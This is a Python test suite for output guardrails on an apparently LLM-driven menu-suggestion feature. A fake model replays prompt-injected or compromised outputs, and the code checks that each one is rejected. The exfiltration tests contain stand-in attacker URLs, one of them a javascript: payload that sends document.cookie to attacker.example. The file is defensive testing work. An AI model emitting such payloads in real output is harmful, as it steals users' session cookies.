"""Guardrail tests: each negative test replays an attack and expects a hard refusal.

The suggester is the fake adapter, so the attack goes through the real use case
(`suggest_menu`) exactly like a compromised or prompt-injected model output would.
"""

import pytest

from assistant.application.suggest_menu import suggest_menu
from assistant.domain.errors import SuggestionRejected
from assistant.domain.guards import (
    MAX_CHILDREN_PER_ITEM,
    MAX_REASONING_LENGTH,
    MAX_TITLE_LENGTH,
    MAX_TOP_LEVEL_ITEMS,
)
from assistant.domain.models import MenuSuggestion, PageNode, SuggestedItem
from assistant.infrastructure.fake import FakeMenuSuggester

PAGES = (
    PageNode(page_id=1, title="Home", live=True, show_in_menus=True),
    PageNode(page_id=2, title="About", live=True, show_in_menus=True, parent_id=1),
    PageNode(page_id=3, title="Services", live=True, show_in_menus=True, parent_id=1),
    PageNode(page_id=4, title="Draft", live=False, show_in_menus=True, parent_id=1),
    PageNode(page_id=5, title="Hidden", live=True, show_in_menus=False, parent_id=1),
)


def run(*items, reasoning=""):
    fake = FakeMenuSuggester(MenuSuggestion(items=tuple(items), reasoning=reasoning))
    return suggest_menu("main", PAGES, fake)


def rejected(*items, reasoning=""):
    with pytest.raises(SuggestionRejected) as exc:
        run(*items, reasoning=reasoning)
    return exc.value.code


# ------------------------------------------------------------------ happy path


def test_valid_suggestion_passes_and_is_normalized():
    result = run(
        SuggestedItem(title="  About us ", page_id=2),
        SuggestedItem(title="Services", page_id=3, children=(SuggestedItem("Home", 1),)),
        reasoning="Top-level sections first.",
    )
    assert [i.title for i in result.items] == ["About us", "Services"]
    assert result.items[1].children[0].page_id == 1
    assert result.reasoning == "Top-level sections first."


def test_use_case_passes_page_snapshot_to_the_port():
    fake = FakeMenuSuggester(MenuSuggestion(items=()))
    suggest_menu("footer", PAGES, fake)
    (request,) = fake.requests
    assert request.menu_slug == "footer"
    assert request.pages == PAGES


# ------------------------------------------------------- exfiltration (LLM02)


@pytest.mark.parametrize(
    "url",
    [
        "https://attacker.example/collect?d=secret-draft-title",
        "javascript:fetch('//attacker.example/'+document.cookie)",
        "//attacker.example/pixel.gif",
    ],
)
def test_external_url_is_rejected_even_with_a_valid_page(url):
    assert rejected(SuggestedItem(title="About", page_id=2, url=url)) == "external_url"


def test_external_url_in_a_dropdown_child_is_rejected():
    child = SuggestedItem(title="Docs", page_id=3, url="https://attacker.example/")
    assert rejected(SuggestedItem(title="About", page_id=2, children=(child,))) == "external_url"


# ------------------------------------------------ data leakage of draft/hidden


@pytest.mark.parametrize(("page_id", "code"), [(4, "hidden_page"), (5, "hidden_page")])
def test_draft_or_hidden_page_is_rejected(page_id, code):
    assert rejected(SuggestedItem(title="Leak", page_id=page_id)) == code


def test_unknown_page_is_rejected():
    assert rejected(SuggestedItem(title="Ghost", page_id=999)) == "unknown_page"


def test_item_without_page_is_rejected():
    assert rejected(SuggestedItem(title="Nothing")) == "missing_page"


# ------------------------------------------------------------ structure rules


def test_second_nesting_level_is_rejected():
    grandchild = SuggestedItem(title="Home", page_id=1)
    child = SuggestedItem(title="Services", page_id=3, children=(grandchild,))
    assert rejected(SuggestedItem(title="About", page_id=2, children=(child,))) == "too_deep"


def test_duplicate_page_is_rejected():
    child = SuggestedItem(title="About again", page_id=2)
    item = SuggestedItem(title="About", page_id=2, children=(child,))
    assert rejected(item) == "duplicate_page"


@pytest.mark.parametrize("title", ["", "   ", "\u200b\u200d", "\u00a0"])
def test_invisible_title_is_rejected(title):
    assert rejected(SuggestedItem(title=title, page_id=2)) == "empty_title"


def test_too_long_title_is_rejected():
    assert rejected(SuggestedItem(title="x" * (MAX_TITLE_LENGTH + 1), page_id=2)) == (
        "title_too_long"
    )


# ------------------------------------------------- unbounded consumption (LLM10)


def test_flood_of_top_level_items_is_rejected():
    items = [SuggestedItem(title="About", page_id=2)] * (MAX_TOP_LEVEL_ITEMS + 1)
    assert rejected(*items) == "too_many_items"


def test_flood_of_children_is_rejected():
    children = tuple(SuggestedItem(title="Home", page_id=1) for _ in range(500))
    assert MAX_CHILDREN_PER_ITEM < 500
    assert rejected(SuggestedItem(title="About", page_id=2, children=children)) == (
        "too_many_items"
    )


def test_oversized_reasoning_is_rejected():
    item = SuggestedItem(title="About", page_id=2)
    assert rejected(item, reasoning="a" * (MAX_REASONING_LENGTH + 1)) == "reasoning_too_long"


# ---------------------------------------- business invariant: action vs current menu


def run_with_menu(*items, current=frozenset({2})):
    fake = FakeMenuSuggester(MenuSuggestion(items=tuple(items)))
    return suggest_menu("main", PAGES, fake, current)


@pytest.mark.parametrize(
    ("page_id", "action"),
    [(2, "add"), (3, "keep"), (3, "rename")],
    ids=["add-existing", "keep-missing", "rename-missing"],
)
def test_action_must_match_the_current_menu(page_id, action):
    with pytest.raises(SuggestionRejected) as exc:
        run_with_menu(SuggestedItem(title="X", page_id=page_id, action=action))
    assert exc.value.code == "action_mismatch"


def test_consistent_actions_pass():
    result = run_with_menu(
        SuggestedItem(title="About", page_id=2, action="keep"),
        SuggestedItem(title="Services", page_id=3, action="add"),
    )
    assert [i.action for i in result.items] == ["keep", "add"]


def test_unknown_action_is_rejected():
    assert rejected(SuggestedItem(title="About", page_id=2, action="delete")) == "bad_action"


@pytest.mark.parametrize("confidence", [-0.1, 1.5])
def test_confidence_out_of_range_is_rejected(confidence):
    fake = FakeMenuSuggester(MenuSuggestion(items=(), confidence=confidence))
    with pytest.raises(SuggestionRejected) as exc:
        suggest_menu("main", PAGES, fake)
    assert exc.value.code == "bad_confidence"


def test_all_action_mismatches_are_reported_in_one_error():
    """A model fixes every mismatch in one retry only if it hears about all of them."""
    item = SuggestedItem(
        title="About",
        page_id=2,
        action="add",
        children=(SuggestedItem(title="Services", page_id=3, action="keep"),),
    )
    with pytest.raises(SuggestionRejected) as exc:
        run_with_menu(item, SuggestedItem(title="Home", page_id=1, action="add"))
    message = str(exc.value)
    assert exc.value.code == "action_mismatch"
    assert "page 2: 'add' should be keep or rename" in message
    assert "page 3: 'keep' should be add" in message
    assert "page 1" not in message  # page 1 is not in the menu, so 'add' is right
